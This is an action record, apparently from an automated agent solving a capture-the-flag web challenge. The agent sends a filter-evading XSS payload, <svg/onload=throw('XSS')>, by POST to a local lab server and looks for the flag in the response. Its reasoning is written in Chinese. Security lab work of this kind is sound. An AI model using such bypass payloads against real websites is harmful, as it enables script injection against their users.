# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试完全不含a/c字符的SVG+throw payload绕过过滤并获取flag

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 验证不含a/c字符的svg+throw payload是否绕过过滤并触发XSS或返回flag","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"POST","post-params":"name=\u003csvg/onload=throw('XSS')\u003e","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32786/page"},"human_readable_thought":"测试完全不含a/c字符的SVG+throw payload绕过过滤并获取flag","identifier":"xss_no_ac_svg_throw_bypass","next_movements":[{"id":"xss_no_a_payload_bypass","op":"doing"}]}
```

